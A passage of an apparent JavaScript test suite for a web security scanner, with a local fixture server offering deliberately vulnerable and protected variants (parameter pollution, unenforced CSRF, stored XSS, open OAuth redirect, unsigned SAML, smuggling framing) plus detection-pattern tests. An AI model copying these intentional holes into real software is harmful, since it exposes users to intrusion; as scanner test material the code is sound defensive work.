          while (healthHits.length && healthHits[0] < now - 2000) healthHits.shift();
          if (isProtected && healthHits.length > 20) return send(429, 'rate limited');
          return send(200, '{"ok":true}', { 'content-type': 'application/json' });
        }
        case '/cart':
          return send(200, '<html><body><form method="post" action="/cart/add">'
            + '<input type="hidden" name="csrf_token" value="cart-csrf">'
            + '<input name="productId" value="1"><input name="quantity" value="1">'
            + '<input name="price" value="100"><input name="coupon">'
            + '<input name="currency" value="USD"></form></body></html>');
        case '/cart/add': {
          const fields = new URLSearchParams(body);
          // Vulnerable: duplicate parameters — the last value wins
          // over the validated first one (parameter pollution).
          const lastOf = (name, dflt) => {
            const all = fields.getAll(name);
            return all.length ? all[all.length - 1] : dflt;
          };
          const quantity = Number(isProtected
            ? (fields.get('quantity') || 1) : lastOf('quantity', '1'));
          const price = Number(isProtected
            ? (fields.get('price') || 100) : lastOf('price', '100'));
          const coupon = fields.get('coupon') || '';
          const currency = fields.get('currency') || 'USD';
          if (isProtected) {
            // The protected fixture enforces the CSRF token; the
            // vulnerable one carries the field but never checks it.
            if (fields.get('csrf_token') !== 'cart-csrf') return send(403, 'invalid csrf token');
            if (!Number.isInteger(quantity) || quantity < 1 || quantity > 100) {
              return send(400, 'invalid quantity');
            }
            if (price !== 100) return send(400, 'invalid price');
            if (coupon) return send(400, 'unknown coupon');
            if (!['USD', 'EUR'].includes(currency)) return send(400, 'invalid currency');
            const idemKey = req.headers['idempotency-key'];
            if (idemKey && idempotencyKeys.has(idemKey)) {
              return send(200, `cart updated total: ${quantity * 100} ${currency} cartId: ${idempotencyKeys.get(idemKey)}`);
            }
            cartCounter += 1;
            if (idemKey) idempotencyKeys.set(idemKey, cartCounter);
            return send(200, `cart updated total: ${quantity * 100} ${currency}`
              + (idemKey ? ` cartId: ${cartCounter}` : ''));
          }
          const total = coupon ? 0 : quantity * price;
          const vulnIdem = req.headers['idempotency-key'];
          if (vulnIdem) cartCounter += 1;
          return send(200, `cart updated${coupon ? ' discount applied' : ''} total: ${total} ${currency}`
            + (vulnIdem ? ` cartId: ${cartCounter}` : ''));
        }
        case '/upload': {
          if (req.method === 'GET') {
            return send(200, '<html><body><form method="post" action="/upload" '
              + 'enctype="multipart/form-data"><input type="file" name="file"></form></body></html>');
          }
          if (isProtected && /filename="[^"]+\.(php|html)"/.test(body)) {
            return send(415, 'unsupported file type');
          }
          return send(200, 'file uploaded and stored');
        }
        case '/webhooks/payment':
          return isProtected ? send(401, 'signature required') : send(200, 'webhook accepted');
        case '/graphql': {
          let query = '';
          let isBatch = false;
          try {
            const parsed = JSON.parse(body || '{}');
            isBatch = Array.isArray(parsed);
            query = isBatch ? '' : (parsed.query || '');
          } catch { query = ''; }
          const json = (status, obj) => send(status, JSON.stringify(obj),
            { 'content-type': 'application/json' });
          if (req.method === 'GET') {
            const getQuery = url.searchParams.get('query') || '';
            if (isProtected) return json(405, { errors: [{ message: 'mutations require POST' }] });
            if (/mutation/.test(getQuery)) return json(200, { data: { __typename: 'Mutation' } });
            return json(200, { data: { __typename: 'Query' } });
          }
          if (query === '{__typename') {
            return isProtected
              ? json(400, { errors: [{ message: 'syntax error' }] })
              : json(400, { errors: [{ message: 'stack trace at resolver (/var/www/app.js:10:5)' }] });
          }
          const sensitiveField = ['users', 'me', 'admin']
            .find((f) => new RegExp(`\\{${f}\\{`).test(query));
          if (sensitiveField) {
            if (isProtected) return json(401, { errors: [{ message: 'unauthorized' }] });
            const record = { id: 1, email: 'alice@fixture-shop.test' };
            return json(200, { data: { [sensitiveField]: sensitiveField === 'users' ? [record] : record } });
          }
          if (isBatch) {
            return isProtected ? json(400, { errors: [{ message: 'batching disabled' }] })
              : json(200, [{ data: { __typename: 'Query' } }]);
          }
          if (query.includes('__schema') && query.includes('types')) {
            return isProtected
              ? json(400, { errors: [{ message: 'query depth limit exceeded' }] })
              : json(200, { data: { __schema: { types: [] } } });
          }
          if (query.includes('__schema')) {
            return isProtected
              ? json(400, { errors: [{ message: 'introspection disabled' }] })
              : json(200, { data: { __schema: { queryType: { name: 'Query' } } } });
          }
          if (/a19:/.test(query)) {
            if (isProtected) return json(400, { errors: [{ message: 'alias limit exceeded' }] });
            const data = {};
            for (let i = 0; i < 20; i += 1) data[`a${i}`] = 'Query';
            return json(200, { data });
          }
          if (query.includes('usr')) {
            return isProtected
              ? json(400, { errors: [{ message: 'unknown field' }] })
              : json(400, { errors: [{ message: 'Cannot query field "usr". Did you mean "user"?' }] });
          }
          return json(200, { data: { __typename: 'Query' } });
        }
        case '/admin':
          return isProtected ? send(302, '', { location: '/login' })
            : send(200, '<html><body>admin dashboard</body></html>');
        case '/debug':
          return isProtected ? send(404, 'nope')
            : send(200, '<html><body>debug info</body></html>');
        case '/openapi.json':
          return isProtected ? send(404, 'nope')
            : send(200, '{"openapi":"3.0.0","paths":{}}', { 'content-type': 'application/json' });
        case '/robots.txt':
          return send(200, isProtected ? 'User-agent: *\n' : 'User-agent: *\nDisallow: /admin\nDisallow: /debug\n');
        case '/sitemap.xml':
          return send(200, '<?xml version="1.0"?><urlset><url><loc>/search?q=hello</loc></url></urlset>');
        case '/.well-known/security.txt':
        case '/.well-known/change-password':
          return isProtected ? send(200, 'ok') : send(404, 'nope');
        case '/shell.php':
          return isProtected ? send(404, 'nope') : send(200, '<html><body>webshell uid=0(root) gid=0(root)</body></html>');
        case '/install':
          return isProtected ? send(404, 'nope') : send(200, '<html><body>install setup create admin</body></html>');
        case '/api/admin/users':
          return isProtected ? send(401, '{"error":"unauthorized"}', {'content-type':'application/json'}) : send(200, '[{"id":1,"email":"a@example.com","role":"admin"}]', {'content-type':'application/json'});
        case '/cron':
          return isProtected ? send(401, 'auth required') : send(200, 'cron ran ok processed');
        case '/phpmyadmin':
          return isProtected ? send(404, 'nope') : send(200, '<html><body>phpMyAdmin login password</body></html>');
        case '/api/import':
          return isProtected ? send(400, 'bad request') : send(500, 'unserialize error __wakeup failed');
        case '/uploads/':
          return isProtected ? send(403, 'forbidden') : send(200, '<html><title>Index of /uploads</title>Parent Directory</html>');
        case '/comments': {
          if (req.method === 'POST') {
            const fields = new URLSearchParams(body);
            comments.push(fields.get('comment') || '');
            return send(200, 'thanks for your comment');
          }
          const listed = comments
            .map((c) => `<div class="comment">${isProtected ? esc(c) : c}</div>`).join('');
          return send(200, '<html><body><form method="post" action="/comments">'
            + '<input name="name"><input name="comment"></form>'
            + listed + '</body></html>');
        }
        case '/account': {
          const user = sessionUser();
          if (!user) return send(401, 'unauthorized');
          return send(200, `<html><body>private account owner ${user} balance 42</body></html>`);
        }
        case '/2fa':
          return isProtected
            ? send(200, '<html><body><p>Two-factor authentication (TOTP)</p>'
              + '<form method="post" action="/api/2fa/verify"><input name="code"></form></body></html>')
            : send(404, 'nope');
        case '/api/2fa/verify': {
          let code = '';
          try { code = JSON.parse(body || '{}').code || ''; } catch { code = ''; }
          if (!isProtected && code === '000000') {
            return send(200, '{"verified":true}', {
              'content-type': 'application/json',
              'set-cookie': 'session=fixture-2fa; Path=/',
            });
          }
          twoFaAttempts += 1;
          if (isProtected && twoFaAttempts > 3) {
            return send(429, '{"error":"too many attempts"}', { 'content-type': 'application/json' });
          }
          return send(401, '{"error":"invalid code"}', { 'content-type': 'application/json' });
        }
        case '/.well-known/openid-configuration': {
          const origin = `http://${req.headers.host}`;
          return send(200, JSON.stringify(isProtected ? {
            issuer: origin,
            authorization_endpoint: `${origin}/oauth/authorize`,
            token_endpoint: `${origin}/oauth/token`,
            grant_types_supported: ['authorization_code', 'refresh_token'],
            response_types_supported: ['code'],
            code_challenge_methods_supported: ['S256'],
          } : {
            issuer: origin,
            authorization_endpoint: `${origin}/oauth/authorize`,
            token_endpoint: `${origin}/oauth/token`,
            grant_types_supported: ['authorization_code', 'implicit', 'password'],
            response_types_supported: ['code', 'token', 'id_token token'],
          }), { 'content-type': 'application/json' });
        }
        case '/oauth/authorize': {
          const redirectUri = url.searchParams.get('redirect_uri') || '';
          if (!isProtected) {
            return send(302, '', { location: `${redirectUri}?code=fixture-code` });
          }
          let redirectOk = false;
          try {
            const parsed = new URL(redirectUri);
            redirectOk = parsed.host === req.headers.host
              && parsed.pathname === '/oauth/callback';
          } catch { redirectOk = false; }
          if (!redirectOk) return send(400, 'invalid redirect_uri');
          if (!url.searchParams.get('state') || !url.searchParams.get('code_challenge')) {
            return send(400, 'state and code_challenge (PKCE) required');
          }
          return send(200, 'consent: authorize access?');
        }
        case '/saml/metadata': {
          const origin = `http://${req.headers.host}`;
          return send(200, isProtected
            ? `<EntityDescriptor entityID="${origin}"><SPSSODescriptor WantAssertionsSigned="true" AuthnRequestsSigned="true">`
              + '<KeyDescriptor><X509Certificate>FIXTURECERT</X509Certificate></KeyDescriptor>'
              + `<AssertionConsumerService Location="https://${req.headers.host}/saml/acs"/></SPSSODescriptor></EntityDescriptor>`
            : `<EntityDescriptor entityID="${origin}"><SPSSODescriptor WantAssertionsSigned="false" AuthnRequestsSigned="false">`
              + `<AssertionConsumerService Location="${origin}/saml/acs"/></SPSSODescriptor></EntityDescriptor>`,
          { 'content-type': 'application/xml' });
        }
        case '/saml/acs': {
          if (isProtected) return send(400, 'invalid signature');
          return send(200, 'welcome dashboard', {
            'set-cookie': 'session=fixture-saml; Path=/',
          });
        }
        case '/checkout/success':
        case '/order/complete':
        case '/payment/success':
        case '/checkout/complete':
          return isProtected
            ? send(302, '', { location: '/login' })
            : send(200, '<html><body>order confirmed, payment successful, thank you for your order</body></html>');
        default:
          if (!isProtected && url.pathname==='/' && url.searchParams.get('debug')==='1') return send(200,'<html><body>debug config environment stack trace</body></html>');
          if (url.pathname.startsWith('/pangoline-not-found-')) {
            return send(404, isProtected ? 'Not found' : 'Error: stack trace at handler (/var/www/app.js:10:5)');
          }
          return send(404, 'nope');
      }
    });
  });
  // WebSocket handshake: the vulnerable fixture accepts /ws from ANY
  // Origin (the cross-site WebSocket hijacking shape); the protected
  // one refuses every upgrade and other paths are refused too.
  server.on('upgrade', (req, socket) => {
    let pathname = '/';
    try { pathname = new URL(req.url, 'http://fixture').pathname; } catch { /* default */ }
    if (isProtected || pathname !== '/ws') {
      socket.end('HTTP/1.1 403 Forbidden\r\nConnection: close\r\nContent-Length: 0\r\n\r\n');
      return;
    }
    socket.end('HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n');
  });
  // Raw front-end simulating a proxy hop for the smuggling-
  // indicator probes: ambiguous framing (CL+TE, duplicate CL,
  // obfuscated TE) is accepted by the vulnerable variant and
  // rejected 400 by the protected one; everything else is piped
  // through to the HTTP fixture unchanged.
  const net = require('node:net');
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const innerPort = server.address().port;
      const front = net.createServer((socket) => {
        let buffered = Buffer.alloc(0);
        const onData = (chunk) => {
          buffered = Buffer.concat([buffered, chunk]);
          const headEnd = buffered.indexOf('\r\n\r\n');
          if (headEnd < 0 && buffered.length < 16384) return;
          socket.removeListener('data', onData);
          const head = buffered.subarray(0, headEnd < 0 ? buffered.length : headEnd)
            .toString('latin1').toLowerCase();
          const clCount = (head.match(/\r\ncontent-length\s*:/g) || []).length;
          const ambiguous = (clCount > 0 && head.includes('transfer-encoding'))
            || clCount > 1 || head.includes('transfer-encoding:\x0b');
          if (ambiguous) {
            socket.end(isProtected
              ? 'HTTP/1.1 400 Bad Request\r\nConnection: close\r\nContent-Length: 0\r\n\r\n'
              : 'HTTP/1.1 200 OK\r\nConnection: close\r\nContent-Length: 2\r\n\r\nok');
            return;
          }
          const upstream = net.connect(innerPort, '127.0.0.1', () => {
            upstream.write(buffered);
            socket.pipe(upstream);
            upstream.pipe(socket);
          });
          upstream.on('error', () => socket.destroy());
          socket.on('error', () => upstream.destroy());
        };
        socket.on('data', onData);
        socket.on('error', () => {});
      });
      front.listen(0, '127.0.0.1', () => {
        t.after(() => new Promise((done) => {
          front.close(() => server.close(done));
          if (front.closeAllConnections) front.closeAllConnections();
          if (server.closeAllConnections) server.closeAllConnections();
        }));
        resolve(`http://127.0.0.1:${front.address().port}`);
      });
    });
  });
}

async function deepRun(t, { protected: isProtected, realEngines = false }) {
  const target = await deepFixtureServer(t, { protected: isProtected });
  const { base, dir } = await start(t, { devMode: true });
  // Isolate HOME so dev auto-detection (~/workspace/tools/pentest/bin)
  // finds no external engines: absent rows are deterministic here.
  // The dedicated proof test runs with realEngines instead.
  const savedHome = process.env.HOME;
  if (!realEngines) process.env.HOME = dir;
  const op = await operatorToken(base);
  const started = Date.now();
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: {
      targetType: 'url', url: `${target}/`, profile: 'deep-deterministic',
      authorized: true,
      testAccounts: [
        { label: 'alice-account', username: 'alice', password: DEEP_PASSWORDS.alice },
        { label: 'bob-account', username: 'bob', password: DEEP_PASSWORDS.bob, loginUrl: `${target}/login` },
      ],
    },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  assert.equal(created.data.run.progress.total, plannedTotal('url', 'deep-deterministic'));
  assert.ok('phase' in created.data.run);
  const { run, results } = await pollRun(base, op, created.data.run.id,
    // Engine budget default is 2700s; allow built-in phases + budget.
    realEngines ? 1200000 : 90000);
  if (!realEngines) process.env.HOME = savedHome;
  return { base, dir, op, run, results, durationMs: Date.now() - started };
}

test('deep profile: planned total, vulnerable fixture findings, credentials never stored', async (t) => {
  assert.equal(plannedTotal('url', 'deep-deterministic'), 193);
  const { base, dir, op, run, results, durationMs } = await deepRun(t, { protected: false });
  assert.equal(run.status, 'complete', JSON.stringify(run));
  assert.equal(run.phase, 'abuse-limits');
  assert.equal(run.progress.done, results.length);
  assert.equal(run.progress.total, results.length);
  assert.equal(results.length, plannedTotal('url', 'deep-deterministic'));
  assert.equal(run.counts.manual, 7);
  assert.equal(results.filter((r) => r.level === 'deep').length, DEEP_EXTRA_CHECK_COUNT);
  assert.ok(run.requestsMade <= 900, `deep requests ${run.requestsMade}`);
  t.diagnostic(`deep vulnerable: ${results.length} checks, ${run.requestsMade} requests, ${durationMs}ms, counts ${JSON.stringify(run.counts)}`);
  for (const id of ['deep:xss-reflected', 'deep:sqli-error', 'deep:sqli-boolean',
    'deep:ssti', 'deep:path-traversal', 'deep:command-injection',
    'deep:open-redirect', 'deep:ssrf-param', 'deep:idor-bola',
    'deep:negative-quantity', 'deep:price-tamper', 'deep:coupon-tamper',
    'deep:graphql-depth', 'deep:graphql-alias-batch',
    'deep:graphql-field-suggestion', 'deep:jwt-none-alg',
    'deep:upload-rejection', 'deep:webhook-signature',
    'deep:login-rate-limit', 'deep:session-fixation',
    'deep:admin-surface', 'deep:openapi-swagger', 'deep:backup-sourcemap',
    'deep:content-discovery', 'class:graphql-introspection',
    'deep:js-secrets', 'deep:image-anomaly', 'deep:csrf-enforcement',
    'deep:websocket-origin',
    'deep:backdoor-shell-paths','deep:backdoor-webshell-signature','deep:backdoor-debug-endpoints','deep:backdoor-install-setup','deep:backdoor-unauth-admin-api','deep:backdoor-default-creds-surface','deep:backdoor-cron-unauth','deep:backdoor-upload-execute','deep:backdoor-ssrf-internal','deep:backdoor-deserialization','deep:backdoor-hidden-params','deep:backdoor-listing-upload-dirs',
    'deep:auth-2fa-surface', 'deep:auth-2fa-verify-bypass',
    'deep:oauth-discovery', 'deep:oauth-redirect-uri', 'deep:oauth-state-pkce',
    'deep:saml-metadata', 'deep:saml-acs-unsigned', 'deep:login-enumeration',
    'deep:http-smuggling-indicators', 'deep:cache-deception',
    'deep:cache-poisoning-unkeyed', 'deep:header-override-access',
    'deep:http-parameter-pollution', 'deep:cloud-storage-exposure',
    'deep:cloud-metadata-exposure', 'deep:osint-people-exposure',
    'deep:xss-stored', 'deep:xss-dom-sink', 'deep:xss-postmessage',
    'deep:graphql-field-authz', 'deep:graphql-get-mutation',
    'deep:graphql-error-disclosure', 'deep:race-coupon-double-apply',
    'deep:business-idempotency', 'deep:business-step-skip',
    'deep:business-amount-boundary',]) {
    assert.equal(byId(results, id).status, 'finding', `${id}: ${byId(results, id).evidence}`);
  }
  // The JS-secret finding names the pattern only: the matched key value
  // never appears in any stored result.
  assert.match(byId(results, 'deep:js-secrets').evidence, /AWS access key id/);
  assert.ok(!JSON.stringify(results).includes(FIXTURE_APP_SECRET),
    'JS secret value leaked into stored results');
  // IP/local targets: the DNS CNAME takeover check is not applicable.
  assert.equal(byId(results, 'deep:subdomain-takeover').status, 'inconclusive');
  assert.match(byId(results, 'deep:subdomain-takeover').evidence, /not applicable/);
  // IP target: SPF/DMARC posture is not applicable either.
  assert.equal(byId(results, 'deep:dns-email-auth').status, 'inconclusive');
  assert.equal(byId(results, 'deep:test-account-login').status, 'blocked');
  assert.match(byId(results, 'deep:test-account-login').evidence, /alice-account.*succeeded/);
  for (const tool of ['httpx', 'katana', 'ffuf', 'nuclei', 'dalfox', 'sqlmap', 'commix', 'nikto', 'zap', 'nmap']) {
    const row = byId(results, `engine:${tool}`);
    assert.ok(row, `engine row for ${tool}`);
    assert.equal(row.status, 'inconclusive', `${tool}: ${row.evidence}`);
    assert.match(row.evidence, new RegExp(`engine:${tool} absent`));
  }
  // Credentials nowhere: results, run view, report, list, DB files.
  const report = await req(base, 'GET', `/api/security-test/runs/${run.id}/report`, { token: op });
  const list = await req(base, 'GET', '/api/security-test/runs', { token: op });
  const audit = await req(base, 'GET', '/api/admin/audit', { token: op });
  const exported = await req(base, 'GET', '/api/security-test/runs/export?format=json', { token: op });
  assert.ok(audit.data.audit.some((a) => a.action === 'security_test.start' && a.target === run.id));
  assert.ok(audit.data.audit.some((a) => a.action === 'security_test.complete' && a.target === run.id));
  const blob = JSON.stringify({
    run, results, report: report.data, list: list.data,
    audit: audit.data, exported: exported.data,
  });
  for (const password of Object.values(DEEP_PASSWORDS)) {
    assert.ok(!blob.includes(password), 'test account password leaked into API output');
  }
  const fs = require('node:fs');
  const path = require('node:path');
  for (const file of ['backend.db', 'backend.db-wal', 'backend.db-shm']) {
    const full = path.join(dir, file);
    if (!fs.existsSync(full)) continue;
    const raw = fs.readFileSync(full).toString('latin1');
    for (const password of Object.values(DEEP_PASSWORDS)) {
      assert.ok(!raw.includes(password), `test account password persisted in ${file}`);
    }
  }
});

test('deep profile: protected fixture, same set, fewer findings, IDOR/business blocked', async (t) => {
  const vuln = await deepRun(t, { protected: false });
  const prot = await deepRun(t, { protected: true });
  assert.equal(prot.run.status, 'complete', JSON.stringify(prot.run));
  assert.equal(prot.results.length, vuln.results.length, 'same check set both variants');
  assert.deepEqual(prot.results.map((r) => r.checkId), vuln.results.map((r) => r.checkId));
  assert.ok(prot.run.counts.finding < vuln.run.counts.finding,
    `protected findings ${prot.run.counts.finding} !< vulnerable ${vuln.run.counts.finding}`);
  t.diagnostic(`deep protected: ${prot.results.length} checks, ${prot.run.requestsMade} requests, ${prot.durationMs}ms, counts ${JSON.stringify(prot.run.counts)}`);
  for (const id of ['deep:idor-bola', 'deep:negative-quantity', 'deep:price-tamper',
    'deep:coupon-tamper', 'deep:upload-rejection', 'deep:webhook-signature',
    'deep:xss-reflected', 'deep:sqli-error', 'deep:open-redirect',
    'deep:jwt-none-alg', 'deep:login-rate-limit', 'deep:session-fixation',
    'deep:rate-limit-general', 'class:graphql-introspection',
    'deep:js-secrets', 'deep:image-anomaly', 'deep:csrf-enforcement',
    'deep:websocket-origin',
    'deep:auth-2fa-surface', 'deep:auth-2fa-verify-bypass',
    'deep:oauth-discovery', 'deep:oauth-redirect-uri', 'deep:oauth-state-pkce',
    'deep:saml-metadata', 'deep:saml-acs-unsigned', 'deep:login-enumeration',
    'deep:http-smuggling-indicators', 'deep:cache-deception',
    'deep:cache-poisoning-unkeyed', 'deep:header-override-access',
    'deep:http-parameter-pollution', 'deep:cloud-storage-exposure',
    'deep:cloud-metadata-exposure', 'deep:osint-people-exposure',
    'deep:xss-stored', 'deep:xss-dom-sink', 'deep:xss-postmessage',
    'deep:graphql-field-authz', 'deep:graphql-get-mutation',
    'deep:graphql-error-disclosure', 'deep:race-coupon-double-apply',
    'deep:business-idempotency', 'deep:business-step-skip',
    'deep:business-amount-boundary',]) {
    assert.equal(byId(prot.results, id).status, 'blocked',
      `${id}: ${byId(prot.results, id).evidence}`);
  }
  assert.equal(byId(prot.results, 'deep:subdomain-takeover').status, 'inconclusive');
  assert.equal(byId(prot.results, 'deep:dns-email-auth').status, 'inconclusive');
});


test('advanced helpers: DOM-XSS scanner and SPF/DMARC assessor (vulnerable vs protected shapes)', () => {
  const vulnJs = "el.innerHTML = location.hash.slice(1);"
    + "window.addEventListener('message', (e) => { document.body.innerHTML = e.data; });";
  const protJs = "el.textContent = location.hash.slice(1);"
    + "window.addEventListener('message', (e) => { if (e.origin !== location.origin) return; document.title = String(e.data); });";
  assert.ok(scanDomXss(vulnJs).dom.length, 'vulnerable DOM sink detected');
  assert.equal(scanDomXss(vulnJs).postMessage, true);
  assert.equal(scanDomXss(protJs).dom.length, 0, 'protected textContent not flagged');
  assert.equal(scanDomXss(protJs).postMessage, false);
  // Missing/weak e-mail authentication vs enforced posture.
  assert.equal(assessEmailAuth([], []).status, 'finding');
  assert.equal(assessEmailAuth(['v=spf1 +all'], ['v=DMARC1; p=none']).status, 'finding');
  assert.match(assessEmailAuth(['v=spf1 +all'], []).evidence, /SPF \+all/);
  assert.equal(assessEmailAuth(
    ['v=spf1 include:_spf.example.net -all'],
    ['v=DMARC1; p=reject; rua=mailto:dmarc@example.net']).status, 'blocked');
  assert.equal(assessEmailAuth(
    ['v=spf1 ~all'], ['v=DMARC1; p=quarantine']).status, 'blocked');
});


test('csrf-enforcement probe: valid fields, 422 pair inconclusive, unenforced still a finding', async (t) => {
  // Sign-up-shaped form (the Gitea shape): every field gets a
  // valid-shaped value, retype matches password, token/hidden untouched.
  const signupForm = { inputs: [
    { name: 'csrf_token', type: 'hidden', value: 'tok123456' },
    { name: 'user_name', type: 'text', value: '' },
    { name: 'email', type: 'email', value: '' },
    { name: 'password', type: 'password', value: '' },
    { name: 'retype', type: 'password', value: '' },
  ] };
  const filled = csrfProbeOverrides(signupForm, 'abc123a');
  assert.match(filled.user_name, /^pangolineprobeabc123a$/);
  assert.equal(filled.email, 'pangolineprobeabc123a@example.com');
  assert.ok(filled.password.length >= 12);
  assert.equal(filled.retype, filled.password);
  assert.ok(!('csrf_token' in filled));

  const res = (status, text = '') => ({ status, text });
  // The exact Gitea artefact: host validation rejects both with 422
  // before CSRF. That pair must be inconclusive, never a finding.
  assert.equal(assessCsrfEnforcement(res(422, 'schema'), res(422, 'schema')).status,
    'inconclusive');
  assert.equal(assessCsrfEnforcement(res(400, 'bad'), res(422, 'schema')).status,
    'inconclusive');
  // Enforced (targeted Gitea proof shape): valid 303, invalid 403.
  assert.equal(assessCsrfEnforcement(res(303), res(403, 'CSRF-TOKEN-MALFORMED')).status,
    'blocked');
  // Negative control: genuinely unenforced — both succeed.
  assert.equal(assessCsrfEnforcement(res(303), res(303)).status, 'finding');
  assert.equal(assessCsrfEnforcement(
    res(200, 'cart updated total: 100'), res(200, 'cart updated total: 100')).status,
    'finding');
  // Login shape: credential check runs identically with a bad token.
  assert.equal(assessCsrfEnforcement(
    res(401, 'invalid credentials'), res(401, 'invalid credentials')).status, 'finding');
  // Stale token (both rejected) and rate limiting are undecidable.
  assert.equal(assessCsrfEnforcement(
    res(403, 'invalid csrf token'), res(403, 'invalid csrf token')).status, 'inconclusive');
  assert.equal(assessCsrfEnforcement(res(303), res(429)).status, 'inconclusive');
  // 200 validation re-renders with different bodies: undecidable.
  assert.equal(assessCsrfEnforcement(
    res(200, 'email already taken for pangolineprobe1b'),
    res(200, 'email already taken for pangolineprobe1a')).status, 'inconclusive');

  // Live fixture pair, validation BEFORE csrf (the host shape that
  // produced the false high): enforced variant must read blocked with
  // valid fields, unenforced variant must still read finding.
  for (const enforced of [true, false]) {
    const server = http.createServer((req, resp) => {
      let body = '';
      req.on('data', (c) => { body += c; });
      req.on('end', () => {
        const f = new URLSearchParams(body);
        const validFields = /^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(f.get('email') || '')
          && f.get('password') && f.get('password') === f.get('retype')
          && (f.get('user_name') || '').length >= 3;
        if (!validFields) { resp.writeHead(422); resp.end('schema validation failed'); return; }
        if (enforced && f.get('csrf_token') !== 'fixture-token') {
          resp.writeHead(403); resp.end('CSRF-TOKEN-MALFORMED'); return;
        }
        resp.writeHead(303, { location: '/welcome' }); resp.end();
      });
    });
    await new Promise((done) => server.listen(0, '127.0.0.1', done));
    t.after(() => server.close());
    const url = `http://127.0.0.1:${server.address().port}/user/sign_up`;
    const post = async (identity, token) => {
      const r = await fetch(url, {
        method: 'POST', redirect: 'manual',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({
          ...csrfProbeOverrides(signupForm, identity), csrf_token: token,
        }).toString(),
      });
      return { status: r.status, text: await r.text() };
    };
    const invalid = await post('fx1a', 'pangoline-invalid-csrf-token');
    const valid = await post('fx1b', 'fixture-token');
    assert.equal(valid.status, 303, `valid fields must pass schema (enforced=${enforced})`);
    assert.equal(assessCsrfEnforcement(valid, invalid).status,
      enforced ? 'blocked' : 'finding',
      `enforced=${enforced}: invalid=${invalid.status} valid=${valid.status}`);
    // And the old blank-field submission really does produce 422/422
    // on this host shape — the artefact, reproduced.
    const blank = async (token) => {
      const r = await fetch(url, {
        method: 'POST', redirect: 'manual',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({
          user_name: 'pangoline-probe-nonexistent',
          password: 'pangoline-probe-wrong-password', email: '', retype: '',
          csrf_token: token,
        }).toString(),
      });
      return { status: r.status, text: await r.text() };
    };
    assert.equal(assessCsrfEnforcement(
      await blank('fixture-token'), await blank('bad')).status, 'inconclusive');
  }
});

test('osint-people-exposure: redacted shape + page path evidence, example.com filtered explicitly', () => {
  assert.equal(redactEmailShape('alice.staff@fixture-shop.test'),
    'a***@fixture-shop.test (local part 11 chars)');
  const scan = scanOsintPeople([
    { path: '/', text: 'alice@example.com bob@example.com pangolineprobe1@example.com '
      + 'alice.staff@fixture-shop.test bob.staff@fixture-shop.test' },
    { path: '/team', text: 'carol.staff@fixture-shop.test alice.staff@fixture-shop.test' },
    { path: '/assets', text: 'icon@2x.png logo@3x.png' },
  ]);
  // alice/bob @example.com test accounts are filtered, visibly counted.
  assert.equal(scan.filteredCount, 3);
  assert.match(scan.evidence, /filtered out as test\/placeholder/);
  assert.match(scan.evidence, /alice\/bob @example\.com test accounts/);
  // 3 staff + 2 asset-shaped = 5 distinct, threshold unchanged.
  assert.equal(scan.emails.length, 5);
  assert.equal(scan.finding, true);
  // Evidence names redacted shape/domain + page path, never full values.
  assert.match(scan.evidence, /a\*\*\*@fixture-shop\.test \(local part 11 chars\) on \/, \/team/);
  assert.match(scan.evidence, /c\*\*\*@fixture-shop\.test \(local part 11 chars\) on \/team/);
  assert.match(scan.evidence, /i\*\*\*@2x\.png \(local part 4 chars\) on \/assets/);
  for (const full of ['alice.staff', 'bob.staff', 'carol.staff', 'alice@example.com']) {
    assert.ok(!scan.evidence.includes(full), `full value leaked: ${full}`);
  }
  // Below threshold stays blocked, shapes still recorded for closure.
  const quiet = scanOsintPeople([
    { path: '/', text: 'alice@example.com support@fixture-shop.test' },
  ]);
  assert.equal(quiet.finding, false);
  assert.equal(quiet.emails.length, 1);
  assert.match(quiet.evidence, /s\*\*\*@fixture-shop\.test/);
});

test('deep profile: old profiles rejected; testAccounts validation (target/origin/count)', async (t) => {
  const target = await deepFixtureServer(t, { protected: true });
  const { base } = await start(t, { devMode: true });
  const op = await operatorToken(base);
  const account = { username: 'alice', password: DEEP_PASSWORDS.alice };
  for (const body of [
    { targetType: 'url', url: `${target}/`, profile: 'safe-baseline', authorized: true, testAccounts: [account] },
    { targetType: 'url', url: `${target}/`, profile: 'full-deterministic', authorized: true, testAccounts: [account] },
    { targetType: 'github', repo: 'acme/shop', authorized: true, testAccounts: [account],
      files: [{ path: 'a.js', content: 'x' }] },
    { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true,
      testAccounts: [account, account, account] },
    { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true,
      testAccounts: [{ ...account, loginUrl: 'https://example.com/login' }] },
    { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true,
      testAccounts: [{ username: 'alice' }] },
    { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true,
      testAccounts: [{ ...account, extra: 'nope' }] },
  ]) {
    const res = await req(base, 'POST', '/api/security-test/runs', { token: op, body });
    assert.equal(res.status, 400, JSON.stringify(res.data));
    assert.ok(!JSON.stringify(res.data).includes(DEEP_PASSWORDS.alice));
  }
  // Deep without accounts: IDOR/login checks inconclusive, run completes.
  const savedHome = process.env.HOME;
  process.env.HOME = '/tmp/pangoline-no-engines-home';
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  const { run, results } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.equal(byId(results, 'deep:idor-bola').status, 'inconclusive');
  assert.match(byId(results, 'deep:idor-bola').evidence, /2 successfully logged-in/);
  assert.equal(byId(results, 'deep:session-fixation').status, 'inconclusive');
  process.env.HOME = savedHome;
});

test('deep profile: real external engines against local fixture (auto-detected)', async (t) => {
  // Uses the operator's local pentest binaries (dev auto-detection)
  // against the local vulnerable fixture only. Skips honestly if
  // the binaries are not installed on this machine.
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
